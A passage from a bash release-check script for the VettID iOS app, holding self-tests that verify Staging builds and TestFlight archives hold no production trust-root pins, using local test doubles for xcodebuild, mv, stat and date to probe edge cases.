  check_no_production_pins "$(app_of Staging)" >/dev/null ||
    { echo "self-test FAILED: the production pins check refused the Staging app" >&2; exit 1; }
  # A case plants an unreadable directory: make the copy writable again before removing it.
  chmod -R u+rwx "$(dirname "${gate_copy}")" 2>/dev/null || true
  rm -rf "$(dirname "${gate_copy}")"
  mkdir -p "$(dirname "${gate_copy}")"
  cp -R "$(app_of Staging)" "${gate_copy}"
  cp "$(app_of Release)/releaselog-pins-production/trusted_root.json" "${gate_copy}/other.bin"
  if errors=$(check_no_production_pins "${gate_copy}" 2>&1 >/dev/null); then
    echo "self-test FAILED: the production pins check accepted a Staging app holding the production root" >&2
    exit 1
  fi
  grep -qF "other.bin" <<<"${errors}" || { echo "self-test FAILED: refused without naming the root: ${errors}" >&2; exit 1; }
  rm "${gate_copy}/other.bin"
  # The same root under names that shasum's printed output writes as escapes (a backslash, a newline): still found, and named
  # as one line each.
  odd_names=('back\slash.bin')
  odd_shown=('back\\slash.bin')
  if printf x >"${gate_copy}/probe"$'\n'"name" 2>/dev/null; then
    rm -f "${gate_copy}/probe"$'\n'"name"
    odd_names+=("new"$'\n'"line.bin")
    odd_shown+=('new\nline.bin')
  fi
  for ((n = 0; n < ${#odd_names[@]}; n++)); do
    cp "$(app_of Release)/releaselog-pins-production/trusted_root.json" "${gate_copy}/${odd_names[n]}"
    if errors=$(check_no_production_pins "${gate_copy}" 2>&1 >/dev/null); then
      echo "self-test FAILED: the production pins check accepted a Staging app holding the production root under the name ${odd_shown[n]}" >&2
      exit 1
    fi
    grep -qF -- "${odd_shown[n]}" <<<"${errors}" ||
      { echo "self-test FAILED: refused the root named ${odd_shown[n]} without naming it: ${errors}" >&2; exit 1; }
    rm "${gate_copy}/${odd_names[n]}"
  done
  mkdir "${gate_copy}/${PINS_DIR}"
  if errors=$(check_no_production_pins "${gate_copy}" 2>&1 >/dev/null); then
    echo "self-test FAILED: the production pins check accepted a Staging app with the pins folder" >&2
    exit 1
  fi
  grep -qF "holds a ${PINS_DIR} entry" <<<"${errors}" || { echo "self-test FAILED: refused without naming the folder: ${errors}" >&2; exit 1; }
  # The same folder named in another case is refused too, on a case-sensitive volume as on any other.
  rmdir "${gate_copy}/${PINS_DIR}"
  mkdir "${gate_copy}/ReleaseLog-Pins-Production"
  if errors=$(check_no_production_pins "${gate_copy}" 2>&1 >/dev/null); then
    echo "self-test FAILED: the production pins check accepted a Staging app with a pins folder in another case" >&2
    exit 1
  fi
  grep -qF "ReleaseLog-Pins-Production" <<<"${errors}" ||
    { echo "self-test FAILED: refused the mixed-case pins folder without naming it: ${errors}" >&2; exit 1; }
  rmdir "${gate_copy}/ReleaseLog-Pins-Production"
  mkdir "${gate_copy}/${PINS_DIR}"
  # A symbolic link of that name, to a folder of another name, is refused too.
  mv "${gate_copy}/${PINS_DIR}" "${gate_copy}/other-pins"
  ln -s other-pins "${gate_copy}/${PINS_DIR}"
  if errors=$(check_no_production_pins "${gate_copy}" 2>&1 >/dev/null); then
    echo "self-test FAILED: the production pins check accepted a Staging app with a symbolic link named ${PINS_DIR}" >&2
    exit 1
  fi
  grep -qF "holds a ${PINS_DIR} entry" <<<"${errors}" || { echo "self-test FAILED: refused the link without naming it: ${errors}" >&2; exit 1; }
  # The app path itself: a symbolic link to a good app, or a file, is refused by both modes, which the real apps pass.
  app_link="${OUT}/planted/app-link"
  for mode_app in "--release-log-gate Release" "--no-production-pins Staging"; do
    mode=${mode_app% *}
    good="$(pwd)/$(app_of "${mode_app#* }")"
    scripts/release-check.sh "${mode}" "${good}" >/dev/null ||
      { echo "self-test FAILED: ${mode} refused the real ${mode_app#* } app" >&2; exit 1; }
    rm -rf "${app_link}"
    ln -s "${good}" "${app_link}"
    if errors=$(scripts/release-check.sh "${mode}" "${app_link}" 2>&1 >/dev/null); then
      echo "self-test FAILED: ${mode} accepted an app path that is a symbolic link to a good app" >&2
      exit 1
    fi
    grep -qF "is a symbolic link" <<<"${errors}" ||
      { echo "self-test FAILED: ${mode} refused a symbolic link to the app for another reason: ${errors}" >&2; exit 1; }
    rm -f "${app_link}"
    printf x >"${app_link}"
    if errors=$(scripts/release-check.sh "${mode}" "${app_link}" 2>&1 >/dev/null); then
      echo "self-test FAILED: ${mode} accepted an app path that is a file" >&2
      exit 1
    fi
    grep -qF "is not a directory" <<<"${errors}" ||
      { echo "self-test FAILED: ${mode} refused a file as the app for another reason: ${errors}" >&2; exit 1; }
    rm -f "${app_link}"
    # The same paths with trailing slashes: a symbolic link with one is refused as the link it is, the good app passes with one
    # or several, and the relative names a refusal lists are relative to the app, not to a path with the slash left on.
    for slashes in / //; do
      ln -s "${good}" "${app_link}"
      if errors=$(scripts/release-check.sh "${mode}" "${app_link}${slashes}" 2>&1 >/dev/null); then
        echo "self-test FAILED: ${mode} accepted '${slashes}' after an app path that is a symbolic link to a good app" >&2
        exit 1
      fi
      grep -qF "is a symbolic link" <<<"${errors}" ||
        { echo "self-test FAILED: ${mode} refused a symbolic link to the app with '${slashes}' for another reason: ${errors}" >&2; exit 1; }
      rm -f "${app_link}"
      scripts/release-check.sh "${mode}" "${good}${slashes}" >/dev/null ||
        { echo "self-test FAILED: ${mode} refused the real ${mode_app#* } app given with '${slashes}' after its path" >&2; exit 1; }
    done
    # The root directory, with any slashes, is not an app.
    for root in / //; do
      if errors=$(scripts/release-check.sh "${mode}" "${root}" 2>&1 >/dev/null); then
        echo "self-test FAILED: ${mode} accepted '${root}' as the app path" >&2
        exit 1
      fi
      grep -qF "is the root directory" <<<"${errors}" ||
        { echo "self-test FAILED: ${mode} refused '${root}' for another reason: ${errors}" >&2; exit 1; }
    done
    # A last component of . or .. names the folder a link points at without being the link, and is refused after any slashes.
    ln -s "${good}" "${app_link}"
    for dots in "/." "/./" "/.." "/../"; do
      if errors=$(scripts/release-check.sh "${mode}" "${app_link}${dots}" 2>&1 >/dev/null); then
        echo "self-test FAILED: ${mode} accepted an app path ending in '${dots}' after a symbolic link to a good app" >&2
        exit 1
      fi
      grep -qF "the app path ends in" <<<"${errors}" ||
        { echo "self-test FAILED: ${mode} refused '${dots}' after a symbolic link for another reason: ${errors}" >&2; exit 1; }
    done
    rm -f "${app_link}"
    slash_app="${OUT}/planted/slash-app/VettID.app"
    rm -rf "$(dirname "${slash_app}")"
    mkdir -p "$(dirname "${slash_app}")"
    cp -R "${good}" "${slash_app}"
    mkdir -p "${slash_app}/Frameworks/nested/${PINS_DIR}"
    errors=$(scripts/release-check.sh "${mode}" "$(pwd)/${slash_app}/" 2>&1 >/dev/null) && errors=
    grep -qE "(: |, )Frameworks/nested/${PINS_DIR}(,|\\)|\$)" <<<"${errors}" ||
      { echo "self-test FAILED: ${mode} did not list the nested pins folder relative to the app when given a path with a slash: ${errors}" >&2; exit 1; }
    rm -rf "$(dirname "${slash_app}")"
  done
  echo "self-test: the staging root hash scan, and the check that a Staging app holds no production pins, refuse what they should"
  # scripts/testflight-archive.sh Staging runs that mirror check on the archive it made: run whole on this run's Staging archive
  # (an xcodebuild shim hands it over instead of archiving again, with the build number the script asked for), it keeps the
  # archive as built, and with a production pins folder planted in it fails naming the folder and removes the archive.
  tf="${OUT}/planted/testflight-probe"
  rm -rf "${tf}"
  mkdir -p "${tf}/bin" "${tf}/out"
  cat >"${tf}/bin/xcodebuild" <<SHIM
#!/usr/bin/env bash
set -euo pipefail
path= build=
for arg in "\$@"; do
  case "\${arg}" in CURRENT_PROJECT_VERSION=*) build=\${arg#CURRENT_PROJECT_VERSION=} ;; esac
done
while [[ \$# -gt 0 ]]; do
  case "\$1" in -archivePath) path=\$2; shift ;; esac
  shift
done
mkdir -p "\$(dirname "\${path}")"
cp -R "$(pwd)/${tf}/archive.xcarchive" "\${path}"
/usr/libexec/PlistBuddy -c "Set :CFBundleVersion \${build}" "\${path}/Products/Applications/VettID.app/Info.plist"
SHIM
  chmod +x "${tf}/bin/xcodebuild"
  # A fixed clock, so that every run of this probe has the same build number and the same archive name.
  printf '#!/bin/sh\necho 202601020304\n' >"${tf}/bin/date"
  chmod +x "${tf}/bin/date"
  tf_day="${tf}/out/2026-01-02"
  tf_target="${tf_day}/VettID-Staging-202601020304.xcarchive"
  tf_archive_in() { PATH="$(pwd)/${tf}/bin:${PATH}" TESTFLIGHT_ARCHIVE_ROOT="$1" scripts/testflight-archive.sh Staging; }
  tf_archive() { tf_archive_in "$(pwd)/${tf}/out"; }
  # The mv shims log each move's source; every source must lie in a working folder (.testflight-archive.*) that is a direct
  # child of the expected folder, the physical parent of the archives folder (given as a path with no link in it).
  tf_parent_is() {
    local expected=$1 log=$2 line
    [[ -s "${log}" ]] || return 1
    while IFS= read -r line; do
      case "${line}" in
        */.testflight-archive.*/*) [[ "${line%%/.testflight-archive.*}" == "${expected}" ]] || return 1 ;;
        *) return 1 ;;
      esac
    done <"${log}"
  }
  tf_parent=$(cd -P "${tf}" && pwd -P)
  cp -R "${OUT}/Staging.xcarchive" "${tf}/archive.xcarchive"
  tf_archive >/dev/null 2>&1 || { echo "self-test FAILED: testflight-archive.sh refused the Staging archive as built" >&2; exit 1; }
  [[ -n "$(find "${tf}/out" -name '*.xcarchive' -maxdepth 2 -print -quit)" ]] ||
    { echo "self-test FAILED: testflight-archive.sh kept no Staging archive" >&2; exit 1; }
  rm -rf "${tf}/out"
  mkdir -p "${tf}/out" "${tf}/archive.xcarchive/Products/Applications/VettID.app/${PINS_DIR}"
  if errors=$(tf_archive 2>&1 >/dev/null); then
    echo "self-test FAILED: testflight-archive.sh kept a Staging archive that holds the production pins folder" >&2
    exit 1
  fi
  grep -qF "holds a ${PINS_DIR} entry" <<<"${errors}" ||
    { echo "self-test FAILED: testflight-archive.sh refused the Staging archive for another reason: ${errors}" >&2; exit 1; }
  [[ -z "$(find "${tf}/out" -name '*.xcarchive' -maxdepth 2 -print -quit)" ]] ||
    { echo "self-test FAILED: testflight-archive.sh left the refused Staging archive behind" >&2; exit 1; }
  # An archive already at the target name (an earlier run's, in the same minute) is left whole by a failing run, and a passing
  # run keeps it too and takes the next free name.
  rm -rf "${tf}/out"
  mkdir -p "${tf_target}"
  printf 'earlier archive\n' >"${tf_target}/marker"
  if tf_archive >/dev/null 2>&1; then
    echo "self-test FAILED: testflight-archive.sh kept a Staging archive that holds the production pins folder (second run)" >&2
    exit 1
  fi
  [[ "$(cat "${tf_target}/marker" 2>/dev/null)" == "earlier archive" && "$(find "${tf}/out" -mindepth 1 -maxdepth 3 | wc -l | tr -d ' ')" == 3 ]] ||
    { echo "self-test FAILED: a failing testflight-archive.sh run touched an earlier archive of the same name or left files behind" >&2; exit 1; }
  rmdir "${tf}/archive.xcarchive/Products/Applications/VettID.app/${PINS_DIR}"
  tf_archive >/dev/null 2>&1 || { echo "self-test FAILED: testflight-archive.sh refused the Staging archive when one of the name exists" >&2; exit 1; }
  [[ "$(cat "${tf_target}/marker" 2>/dev/null)" == "earlier archive" && ! -e "${tf_target}/Products" ]] ||
    { echo "self-test FAILED: testflight-archive.sh wrote into an earlier archive of the same name" >&2; exit 1; }
  [[ -d "${tf_day}/VettID-Staging-202601020304-2.xcarchive/Products" ]] ||
    { echo "self-test FAILED: testflight-archive.sh did not keep the new archive under the next free name" >&2; exit 1; }
  [[ "$(find "${tf}/out" -mindepth 1 -maxdepth 1 | wc -l | tr -d ' ')" == 1 && -z "$(find "${tf}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]] ||
    { echo "self-test FAILED: testflight-archive.sh left its working folder behind, or made it inside the archives folder" >&2; exit 1; }
  # Two runs at the same time, in the same minute: both pass their checks and reach the move together. A mv shim makes them
  # meet there: each run leaves a marker named for its own process, then waits (up to 20 seconds) until a marker of the other
  # run is there too, so that a name chosen before the move would be the same for both. Both archives end up whole under
  # distinct names, neither inside the other, and no claim or working folder is left.
  rm -rf "${tf}/out" "${tf}/meet" "${tf}/mvlog"
  mkdir -p "${tf}/out" "${tf}/slow" "${tf}/meet"
  cat >"${tf}/slow/mv" <<MEET
#!/bin/sh
touch "$(pwd)/${tf}/meet/\${PPID}"
printf '%s\\n' "\$2" >>"$(pwd)/${tf}/mvlog"
i=0
while [ "\$(ls "$(pwd)/${tf}/meet" | grep -vc expired)" -lt 2 ] && [ "\${i}" -lt "\${TF_MEET_LIMIT:-200}" ]; do
  sleep 0.1
  i=\$((i + 1))
done
if [ "\$(ls "$(pwd)/${tf}/meet" | grep -vc expired)" -lt 2 ]; then
  touch "$(pwd)/${tf}/meet/expired"
  exit 1
fi
exec /bin/mv "\$@"
MEET
  chmod +x "${tf}/slow/mv"
  (PATH="$(pwd)/${tf}/slow:${PATH}" tf_archive >/dev/null 2>&1) &
  tf_first=$!
  (PATH="$(pwd)/${tf}/slow:${PATH}" tf_archive >/dev/null 2>&1) &
  tf_second=$!
  # Both runs are always waited for (each ends by itself within the barrier's 20 seconds, by default); a barrier that expired before both
  # runs had left their markers is a failure of its own, named as such, and no run is left behind.
  tf_first_status=0 tf_second_status=0
  wait "${tf_first}" || tf_first_status=$?
  wait "${tf_second}" || tf_second_status=$?
  if [[ -e "${tf}/meet/expired" || "$(find "${tf}/meet" -type f ! -name expired | wc -l | tr -d ' ')" != 2 ]]; then
    echo "self-test FAILED: the two overlapping testflight-archive.sh runs did not both reach the move within the barrier's 20 seconds" >&2
    exit 1
  fi
  [[ "${tf_first_status}" == 0 && "${tf_second_status}" == 0 ]] ||
    { echo "self-test FAILED: one of two overlapping testflight-archive.sh runs failed" >&2; exit 1; }
  # The move's sources (the mv shim logged each one) show where the working archive was: beside the archives folder, never
  # inside it.
  tf_parent_is "${tf_parent}" "${tf}/mvlog" ||
    { echo "self-test FAILED: testflight-archive.sh did not build its working archive directly in ${tf_parent}: $(head -n 1 "${tf}/mvlog" 2>/dev/null)" >&2; exit 1; }
  [[ -z "$(find "${tf_parent}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]] ||
    { echo "self-test FAILED: two overlapping testflight-archive.sh runs left a working folder behind" >&2; exit 1; }
  for kept in "${tf_target}" "${tf_day}/VettID-Staging-202601020304-2.xcarchive"; do
    [[ -f "${kept}/Info.plist" && -d "${kept}/Products/Applications/VettID.app" && -d "${kept}/dSYMs" ]] ||
      { echo "self-test FAILED: two overlapping testflight-archive.sh runs left ${kept##*/} incomplete or missing" >&2; exit 1; }
  done
  [[ "$(find "${tf}/out" -mindepth 1 -maxdepth 1 | wc -l | tr -d ' ')" == 1 &&
    "$(find "${tf_day}" -mindepth 1 -maxdepth 1 | wc -l | tr -d ' ')" == 2 &&
    -z "$(find "${tf_day}" -mindepth 2 -name '*.xcarchive' -print -quit)" ]] ||
    { echo "self-test FAILED: two overlapping testflight-archive.sh runs nested an archive or left files behind" >&2; exit 1; }
  # The barrier itself holds: one run alone at the shim (the other is withheld) waits out a short barrier (20 steps of 0.1
  # second, through TF_MEET_LIMIT) for a partner that never comes, then fails without moving anything. A shim that stops
  # waiting, or that lets the run through, is caught here; the run is waited for, so none is left behind.
  rm -rf "${tf}/meet" "${tf}/negout"
  mkdir -p "${tf}/meet" "${tf}/negout"
  tf_start=${SECONDS}
  (TF_MEET_LIMIT=20 PATH="$(pwd)/${tf}/slow:${PATH}" tf_archive_in "$(pwd)/${tf}/negout" >/dev/null 2>&1) &
  tf_single=$!
  tf_single_status=0
  wait "${tf_single}" || tf_single_status=$?
  tf_waited=$((SECONDS - tf_start))
  if [[ "${tf_single_status}" == 0 || ! -e "${tf}/meet/expired" ]] ||
    [[ -n "$(find "${tf}/negout" -name '*.xcarchive' -print -quit)" ||
      -n "$(find "${tf_parent}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]]; then
    echo "self-test FAILED: a testflight-archive.sh run alone at the barrier did not fail without moving, or left a claim or working folder" >&2
    exit 1
  fi
  [[ "${tf_waited}" -ge 2 ]] ||
    { echo "self-test FAILED: a testflight-archive.sh run alone at the barrier did not wait for a partner" >&2; exit 1; }
  rm -rf "${tf}/meet" "${tf}/negout"
  # An Archives folder that is a symbolic link: the working folder is made directly in the physical parent of the folder it
  # points to (not in the parent of the link, and not above it), and no working folder is left behind.
  mkdir -p "${tf}/linkdir" "${tf}/elsewhere/real" "${tf}/logmv"
  ln -s "$(pwd)/${tf}/elsewhere/real" "${tf}/linkdir/archives"
  printf '#!/bin/sh\nprintf "%%s\\n" "$2" >>"%s/mvlog-link"\nexec /bin/mv "$@"\n' "$(pwd)/${tf}" >"${tf}/logmv/mv"
  chmod +x "${tf}/logmv/mv"
  rm -f "${tf}/mvlog-link"
  PATH="$(pwd)/${tf}/logmv:${PATH}" tf_archive_in "$(pwd)/${tf}/linkdir/archives" >/dev/null 2>&1 ||
    { echo "self-test FAILED: testflight-archive.sh refused an archives folder that is a symbolic link" >&2; exit 1; }
  tf_elsewhere=$(cd -P "${tf}/elsewhere" && pwd -P)
  tf_parent_is "${tf_elsewhere}" "${tf}/mvlog-link" ||
    { echo "self-test FAILED: with a linked archives folder the working archive was not built directly in ${tf_elsewhere}: $(head -n 1 "${tf}/mvlog-link" 2>/dev/null)" >&2; exit 1; }
  [[ -f "${tf}/elsewhere/real/2026-01-02/VettID-Staging-202601020304.xcarchive/Info.plist" ]] &&
    [[ -z "$(find "${tf_elsewhere}" "${tf}/linkdir" "${tf_parent}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]] ||
    { echo "self-test FAILED: with a linked archives folder the archive is not in its place, or a working folder was left behind" >&2; exit 1; }
  rm -rf "${tf}/linkdir" "${tf}/elsewhere" "${tf}/logmv" "${tf}/mvlog-link"
  # A working folder that is on another volume than the day folder (an archives folder that is a mount point) is refused before
  # anything is built, naming the problem. A stat shim reports another device for the working folder.
  mkdir -p "${tf}/difvol" "${tf}/volout"
  # The shim is named through TESTFLIGHT_ARCHIVE_STAT, the script's override for this self-test; it looks at the last argument.
  printf '#!/bin/sh\nfor a; do p=$a; done\ncase "$p" in */.testflight-archive.*) echo 1; exit 0 ;; esac\nexec /usr/bin/stat "$@"\n' >"${tf}/difvol/stat"
  chmod +x "${tf}/difvol/stat"
  if errors=$(TESTFLIGHT_ARCHIVE_STAT="$(pwd)/${tf}/difvol/stat" tf_archive_in "$(pwd)/${tf}/volout" 2>&1 >/dev/null); then
    echo "self-test FAILED: testflight-archive.sh went on although the working folder is on another volume than the archives" >&2
    exit 1
  fi
  grep -qF "are on different volumes" <<<"${errors}" &&
    [[ -z "$(find "${tf}/volout" -name '*.xcarchive' -print -quit)" &&
      -z "$(find "${tf_parent}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]] ||
    { echo "self-test FAILED: the refusal for another volume did not name it, or left a working folder or a claim: ${errors}" >&2; exit 1; }
  [[ ! -e "${tf}/volout/2026-01-02" ]] ||
    { echo "self-test FAILED: a refused run left the day folder it made" >&2; exit 1; }
  rm -rf "${tf}/difvol" "${tf}/volout"
  # A day folder that is a symbolic link to a folder on another volume is refused too (the check follows the link, and reads the
  # physical folder), leaving no working folder, no archive and no claim. The shim reports another device for any path in "othervol".
  mkdir -p "${tf}/lnkvol" "${tf}/lnkout" "${tf}/othervol/real"
  printf '#!/bin/sh\nfor a; do p=$a; done\ncase "$p" in */othervol/*) echo 7; exit 0 ;; esac\nexec /usr/bin/stat "$@"\n' >"${tf}/lnkvol/stat"
  chmod +x "${tf}/lnkvol/stat"
  ln -s "$(pwd)/${tf}/othervol/real" "${tf}/lnkout/2026-01-02"
  if errors=$(TESTFLIGHT_ARCHIVE_STAT="$(pwd)/${tf}/lnkvol/stat" tf_archive_in "$(pwd)/${tf}/lnkout" 2>&1 >/dev/null); then
    echo "self-test FAILED: testflight-archive.sh went on although the day folder is a link to another volume" >&2
    exit 1
  fi
  grep -qF "are on different volumes" <<<"${errors}" &&
    [[ -z "$(find "${tf}/othervol" "${tf}/lnkout" -name '*.xcarchive' -print -quit)" &&
      -z "$(find "${tf_parent}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]] ||
    { echo "self-test FAILED: the refusal for a linked day folder on another volume did not name it, or left a working folder or a claim: ${errors}" >&2; exit 1; }
  rm -rf "${tf}/lnkvol" "${tf}/lnkout" "${tf}/othervol"
  # A stat that fails, or prints nothing, is never taken for the same volume: the run is refused, and leaves nothing (the day
  # folder this run made included).
  mkdir -p "${tf}/badstat" "${tf}/badout"
  for tf_bad in 'exit 1' 'exit 0'; do
    printf '#!/bin/sh\n%s\n' "${tf_bad}" >"${tf}/badstat/stat"
    chmod +x "${tf}/badstat/stat"
    if errors=$(TESTFLIGHT_ARCHIVE_STAT="$(pwd)/${tf}/badstat/stat" tf_archive_in "$(pwd)/${tf}/badout" 2>&1 >/dev/null); then
      echo "self-test FAILED: testflight-archive.sh went on although stat gave no device (${tf_bad})" >&2
      exit 1
    fi
    [[ -n "${errors}" && -z "$(find "${tf}/badout" -name '*.xcarchive' -print -quit)" && ! -e "${tf}/badout/2026-01-02" &&
      -z "$(find "${tf_parent}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]] ||
      { echo "self-test FAILED: a failing stat (${tf_bad}) was not refused with a message, or left a working folder, claim or day folder: ${errors}" >&2; exit 1; }
  done
  rm -rf "${tf}/badstat" "${tf}/badout"
  # Another run that started on the same new day and failed removes the empty day folder it took for its own, while this run is
  # still between its checks and its claim: this run makes the folder again and publishes. The stat shim stands in for the
  # other run, removing the day folder once it has read its device.
  mkdir -p "${tf}/gonestat" "${tf}/goneout"
  printf '#!/bin/sh\nfor a; do p=$a; done\n/usr/bin/stat "$@" || exit 1\ncase "$p" in */goneout/*) rmdir "$p" && touch "$0.removed" ;; esac\n' >"${tf}/gonestat/stat"
  chmod +x "${tf}/gonestat/stat"
  if ! errors=$(TESTFLIGHT_ARCHIVE_STAT="$(pwd)/${tf}/gonestat/stat" tf_archive_in "$(pwd)/${tf}/goneout" 2>&1 >/dev/null); then
    echo "self-test FAILED: testflight-archive.sh did not publish after another run removed the day folder: ${errors}" >&2
    exit 1
  fi
  [[ -e "${tf}/gonestat/stat.removed" ]] ||
    { echo "self-test FAILED: the stat shim did not remove the day folder, so the case tested nothing" >&2; exit 1; }
  [[ -f "${tf}/goneout/2026-01-02/VettID-Staging-202601020304.xcarchive/Info.plist" &&
    -z "$(find "${tf_parent}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]] ||
    { echo "self-test FAILED: after another run removed the day folder the archive is not in its place, or a working folder was left" >&2; exit 1; }
  rm -rf "${tf}/gonestat" "${tf}/goneout"
  # A run that fails after it claimed its name (its mv fails) removes the claim and its working folder, and leaves the archives
  # already there whole.
  mkdir -p "${tf}/failmv"
  printf '#!/bin/sh\nexit 1\n' >"${tf}/failmv/mv"
  chmod +x "${tf}/failmv/mv"
  if PATH="$(pwd)/${tf}/failmv:${PATH}" tf_archive >/dev/null 2>&1; then
    echo "self-test FAILED: testflight-archive.sh succeeded although moving the archive failed" >&2
    exit 1
  fi
  [[ "$(find "${tf}/out" -mindepth 1 -maxdepth 1 | wc -l | tr -d ' ')" == 1 &&
    "$(find "${tf_day}" -mindepth 1 -maxdepth 1 | wc -l | tr -d ' ')" == 2 &&
    -f "${tf_target}/Info.plist" && -f "${tf_day}/VettID-Staging-202601020304-2.xcarchive/Info.plist" ]] ||
    { echo "self-test FAILED: a testflight-archive.sh run whose move failed left its claim or working folder behind, or touched an archive" >&2; exit 1; }
  [[ -z "$(find "${tf_parent}" -maxdepth 1 -name '.testflight-archive.*' -print -quit)" ]] ||
    { echo "self-test FAILED: a testflight-archive.sh run whose move failed left its working folder behind" >&2; exit 1; }
  rm -rf "${tf}"
  echo "self-test: testflight-archive.sh Staging keeps an archive without production pins, refuses and removes one that holds them, never touches an earlier archive of the same name, and keeps two overlapping runs apart"
  rm -rf "$(dirname "${gate_copy}")" "${staging_root}"
  echo "self-test: the release log gate passes the real Release app and refuses each missing or wrong pin, a planted staging root and a marker that is not pinned"
  # --ship, and the check without it, really run the gate: this script, run whole on this run's archives (an xcodebuild
  # shim hands them over instead of archiving again; every other xcodebuild call goes to the real one), passes with the
  # Release archive as built and fails at the gate, naming what is missing, with the same archive after its bundled root
  # was removed while its marker says "pinned".
  probe="${OUT}/planted/ship-probe"
  rm -rf "${probe}"
  mkdir -p "${probe}/bin" "${probe}/archives"
  cp -R "${OUT}/Release.xcarchive" "${OUT}/Staging.xcarchive" "${probe}/archives/"
  real_xcodebuild=$(command -v xcodebuild)
  cat >"${probe}/bin/xcodebuild" <<SHIM
#!/usr/bin/env bash
set -euo pipefail
if [[ "\${1:-}" == archive ]]; then
  config= path=
  while [[ \$# -gt 0 ]]; do
    case "\$1" in -configuration) config=\$2; shift ;; -archivePath) path=\$2; shift ;; esac
    shift
  done
  rm -rf "\${path}"
  cp -R "${probe}/archives/\${config}.xcarchive" "\${path}"
  exit 0
fi
exec "${real_xcodebuild}" "\$@"
SHIM
  chmod +x "${probe}/bin/xcodebuild"
  for flag in --ship ""; do
    PATH="${probe}/bin:${PATH}" RELEASE_CHECK_SHIP_PROBE=1 scripts/release-check.sh ${flag} >/dev/null ||
      { echo "self-test FAILED: the release check refused the pinned Release archive (${flag:-no flag})" >&2; exit 1; }
  done
  cp -R "${probe}/archives/Release.xcarchive" "${probe}/pristine.xcarchive"
  probe_pins="${probe}/archives/Release.xcarchive/Products/Applications/VettID.app/releaselog-pins-production"
  rm "${probe_pins}/trusted_root.json"
  for flag in --ship ""; do
    if errors=$(PATH="${probe}/bin:${PATH}" RELEASE_CHECK_SHIP_PROBE=1 scripts/release-check.sh ${flag} 2>&1 >/dev/null); then
      echo "self-test FAILED: the release check (${flag:-no flag}) accepted a Release archive whose bundled root was removed" >&2
      exit 1
    fi
    grep -qF 'NOT SHIPPABLE' <<<"${errors}" || { echo "self-test FAILED: refused for another reason: ${errors}" >&2; exit 1; }
  done
  # The runs above left their copies as this run's archives: the Release one is the one as built again.
  rm -rf "${OUT}/Release.xcarchive"
  cp -R "${probe}/pristine.xcarchive" "${OUT}/Release.xcarchive"
  rm -rf "${probe}"
  echo "self-test: the release check runs the release log gate (passes the Release archive, refuses one whose pins were removed)"
  # The VettID target's build phase: archiving Release with an Info.plist that says "unpinned" fails at the gate (the
  # compiled code is reused from this run's DerivedData); the archive of this run, made through the same phase, passed it.
  # (INFOPLIST_FILE on the command line applies to every target; xcodebuild has no per-target override, so the failure
  # must name the unpinned marker, which only the VettID target's own gate can say.)
  planted_plist="${OUT}/planted/Info-unpinned.plist"
  mkdir -p "${OUT}/planted"
  cp App/Info.plist "${planted_plist}"
  /usr/libexec/PlistBuddy -c 'Set :VettIDReleaseLogProduction unpinned' "${planted_plist}"
  gate_archive="${OUT}/planted/gate.xcarchive"
  rm -rf "${gate_archive}"
  if errors=$(xcodebuild archive -project VettID.xcodeproj -scheme VettID -configuration Release \
    -destination 'generic/platform=iOS' -archivePath "${gate_archive}" -derivedDataPath "${OUT}/DerivedData" \
    INFOPLIST_FILE="$(pwd)/${planted_plist}" CODE_SIGNING_ALLOWED=NO CODE_SIGNING_REQUIRED=NO CODE_SIGN_IDENTITY= -quiet 2>&1); then
    rm -rf "${gate_archive}" "${planted_plist}"
    echo "self-test FAILED: a Release archive that says unpinned was archived without the release log gate failing it" >&2
    exit 1
  fi
  rm -rf "${gate_archive}" "${planted_plist}"
  grep -qF 'no Release archive without the production release log pins' <<<"${errors}" &&
    grep -qF "VettIDReleaseLogProduction is 'unpinned', expected pinned" <<<"${errors}" ||
    { echo "self-test FAILED: the unpinned Release archive failed for another reason: ${errors}" >&2; exit 1; }
  echo "self-test: the VettID target's release log gate fails an unpinned Release archive"
  unstore Release AppIcon "with the non-production icon name" \
    "plutil -replace CFBundleIcons.CFBundlePrimaryIcon.CFBundleIconName -string AppIcon-NonProduction Info.plist"
  unstore Staging AppIcon-NonProduction "with the production icon name" \
    "plutil -replace CFBundleIcons.CFBundlePrimaryIcon.CFBundleIconName -string AppIcon Info.plist"
fi

echo "release check passed"
